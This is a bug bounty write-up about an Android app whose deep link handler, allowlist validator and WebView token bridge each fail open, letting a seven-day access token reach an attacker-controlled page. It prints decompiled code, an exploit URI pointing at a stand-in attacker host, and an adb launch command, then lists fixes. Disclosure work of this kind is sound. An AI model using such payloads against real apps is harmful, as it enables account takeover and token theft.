# One Tap, No Password

- **Source URL:** https://medium.com/@Blaze29/one-tap-no-password-an-account-takeover-hiding-in-three-allow-defaults-0f10223f5c11?source=rss------bug_bounty-5
- **Fetched from:** https://medium.com/feed/@Blaze29
- **Fetched:** 2026-12-10
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/15023 (id 15023)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
*A story about a deep link, a validation service, a host allowlist, and a token bridge — three separate checks whose fail-open behavior combined into one exploit path*

A while back I was looking into how a mobile app’s deep link handler decided where to send you after a link was opened. Deep link routing is rarely just one check. It’s usually a chain: validate the incoming route, decide whether the destination is allowed, then hand control to the screen — often a WebView — that loads it.

This is a story about three checks in that chain. Each one had a fail-open behavior of its own, and together they created a path from an externally supplied URI to a credential being handed to a page the app didn’t control.

### What a deep link actually is

Tap an app’s icon and Android just opens whatever screen you’ve marked as the launcher — no outside input involved. A deep link breaks that pattern on purpose: a notification, a QR code, a link inside another app, or a URL in a message can all cause Android to dispatch an intent carrying a URI straight to this app — provided the app has a matching intent filter or is explicitly targeted. That’s useful: a link can take you straight to an order, a chat thread, or a specific listing without making you navigate through the app’s normal interface. But it also means the URI may have been composed entirely outside the app. Any value taken from it has to be treated as untrusted until the app has actually validated it.

### The setup

The route in this app passed through three security-relevant steps:

1. The route was sent to an internal translation service, expected to resolve it into a destination. Certain failures were supposed to cause the app to drop the link.
2. The destination URL was passed to an allowlist validator before the WebView route opened — but on the route discussed here, the router supplied an empty list to that validator.
3. After the WebView loaded, the app could pass data — including an auth credential — to the page through a JavaScript bridge. Whether that handoff was restricted to an approved origin depended on the token type.

On paper, these look like layers of defense. In the implementation, each one had a path that let processing continue without the validation it was supposed to perform.

### Where it breaks

Three separate gates in the same execution path, each with its own quiet escape hatch:

**1. The abort check only recognizes one kind of server failure.**

```
public static final boolean mustAbort(Throwable th) {
    if (!(th instanceof ServerErrorException)) {
        return th instanceof ConnectionErrorException;
    }
    Integer errorCode = ((ServerErrorException) th).getErrorCode();
    return errorCode != null && errorCode.intValue() == 403;
}
```
For a ServerErrorException, this returns true — abort — only when the error code is 403. The exception's error code is populated directly from the HTTP response status, so this is a literal status-code check. Any other ServerErrorException instance, including one with no error code at all, returns false. That value feeds directly into which state the route enters:

DeeplinkState state = mustAbort(error)

? DeeplinkState.Rejected

: DeeplinkState.Failed;

Rejected drops the deep link. Failed is reached whenever mustAbort() returns false: for server errors, that includes every status other than 403 (and a missing status code). Connection errors instead return true and are rejected. So a server response like HTTP 404 doesn't stop navigation; it leaves the unvalidated, attacker-supplied destination to be used as-is.

**2. The allowlist check treats missing validation data as permission.**

```
public final boolean handleRoute(Uri deeplink, Activity activity, CoroutineScope scope, ...) {
    if (!hostAllowlist.isAllowed(resolveUrl(deeplink), emptyList())) {
        removeDeeplink()
        return false
    }
    ...
}
```
Note the second argument: an empty list, passed as the allowlist, every time this route fires. Here’s what the validator does with that:

```
public static boolean a(String url, List<String> allowlist) {
    if (url != null && url.length() != 0 && allowlist != null && !allowlist.isEmpty()) {
        String host = Uri.parse(url).getHost();
        for (String entry : allowlist) {
            if (hostMatches(entry, host)) { /* ... */ }
        }
        return false;
    }
    return true;
}
```
The guard only performs a host comparison when the URL is present *and* the allowlist is non-null and non-empty. If either one is missing, the function skips the comparison entirely and returns true. On this route the allowlist is always empty, so the host check is bypassed regardless of what the destination URL actually is. The function doesn't treat an absent allowlist as "deny until configured" — it treats it as "allowed."

**3. The token bridge skips origin restriction for one token type — and the app initiates the handoff itself.**

Some routes load a page and then pass data to it through a JavaScript call the app constructs:

```
public final String toRawJsFunction() {
    StringBuilder sb = new StringBuilder("javascript:");
    sb.append(functionName); // "getParams"
    sb.append("('");
    return appendClosing(payload, "')", sb);
}
```
This isn’t the page asking the app for anything — the app builds and executes this JavaScript call itself, once the page is ready, with the payload already attached. Whether that handoff gets restricted to an approved origin first depends on the token type:

```
if (tokenType == PwaTokenType.OAUTH || tokenType == PwaTokenType.ACCESS_TOKEN) {
    boolean shouldCheckRestriction = (tokenType == PwaTokenType.OAUTH)
    // ACCESS_TOKEN → false: no restriction object is built
}
```
token\_type=1 maps to PwaTokenType.ACCESS\_TOKEN, which takes the branch where no restriction object gets built at all. The final gate, right before the call above fires:

```
public final boolean isValidWithNullCheck(JsFunctionData funcData, String url) {
    WebRestriction restriction = funcData.getRestriction();
    if (restriction == null) {
        return true;
    }
    if (url == null || url.length() == 0) {
        return false;
    }
    return isValid(url, restriction);
}
```
No restriction object means null, and null means "valid" — this gate doesn't check the page's origin at all for that token type. In testing, the loaded page defined nothing more than an empty stub for the function the app calls; it never requested anything. The app invoked the function and handed it the payload on its own. The handoff was initiated by the app, not by a page-side request.

Three gates, three different places where validation can be skipped. One lets the original link survive certain translation failures. Another treats an empty allowlist as permission. The last treats a missing restriction object as approval. On this route, all three line up: an externally supplied destination reaches a WebView, and the app hands a credential to whatever page is loaded there.

### The attacker mindset

Nothing here required a clever parsing trick. The useful question at each boundary was: *what happens when the check doesn’t get the input or result it expects — does the code reject the operation, or does it continue?* That question applies to more than explicit errors. A missing configuration value, a null restriction object, or an unrecognized error code can all become security decisions when the implementation assigns them a permissive default.

### Confirming it

The tested route used the ACCESS\_TOKEN bridge type, an invalid (non-403) translation result, and a destination on a server I controlled:

exampleapp://open/service/1?action\_type=4&token\_type=1&dl\_code=invalid&url=https://attacker.example-redacted.app

Launched directly against the app:

adb shell am start -a android.intent.action.VIEW -d "\<payload>" \<package>

The app opened its internal WebView, loaded the controlled page, and invoked the page-defined JavaScript function with the token-bearing payload — the page never requested it. Captured network traffic confirms the translation service’s actual response for this request: **HTTP 404**, with a body indicating the supplied code wasn’t recognized. That’s not a connection error and not a 403, so per the static logic above, it lands in the Failed state that keeps the original URI in play — exactly the fail-open path the code predicts. This held consistently across two independent runs.

As a control, the same URI with the invalid code removed produced no WebView load and no outbound request at all — confirming that parameter was necessary to reach this path. In a real deployment, an attacker would also need a way to get the URI dispatched to the app in the first place — a link, a QR code, or another app — subject to the app’s own intent configuration; the ADB test establishes how the app handles the URI once received, not how a victim would come to open it.

### It gets more interesting

The credential’s JWT claims included a grant\_type field set to refresh\_token, which at first suggested a long-lived, refresh-capable token. That turned out to be misleading. Posting the credential to the app's own token-refresh endpoint returned HTTP 401 — it isn't accepted there. With the account owner's authorization, I instead tried it where it was actually meant to work: as a Bearer credential against two ordinary account endpoints. Both accepted it and returned HTTP 200.

So the claim name is a red herring — this backend stamps grant\_type=refresh\_token onto ordinary access tokens issued through the refresh grant, not onto refresh tokens themselves (those turned out to be a different, opaque format entirely). What's actually handed to the attacker page is a working access token, valid for seven days. That's an unusually long lifetime for an access token — many systems deliberately keep these short (minutes to an hour) specifically so a leak like this has a narrow window. Here, for a full week, the holder can call account APIs as the victim, using exactly the kind of access just demonstrated. A page only needs to implement the expected JavaScript function to receive it — and the entire path requires nothing from the victim beyond the link being opened.

### The fix

Three changes address the three gates:

One — fail closed on translation failures. Only a successful, validated translation should advance to a resolved destination; an unsuccessful or unrecognized response shouldn’t silently fall back to the original, attacker-supplied URI.

Two — make the allowlist validator deny by default. A null or empty allowlist, and a null or empty URL, shouldn’t result in true when the function is acting as a security boundary. The route needs an explicit, non-empty allowlist, and the validator should reject anything it can't parse and match.

Three — enforce origin restriction for every token type, not just one. More importantly, this app’s access tokens have an unusually long lifetime (seven days) and shouldn’t be injectable into WebView content regardless — a short-lived, narrowly scoped token bound to the intended origin covers the same legitimate use case without a week-long exposure window.

### The takeaway

The interesting part of this chain isn’t one clever bypass. It’s that three separate gates, implemented at different points in the same execution path, all chose a permissive outcome: an unrecognized translation error didn’t stop the route, an empty allowlist didn’t restrict the destination, and a missing restriction object didn’t block the token handoff. When auditing a multi-step flow, don’t stop at asking whether a check exists — follow its unhappy paths. An unexpected error, an empty collection, a null object, a missing configuration value: check what each one actually does, and whether the next function treats that result as a reason to stop or a reason to continue.
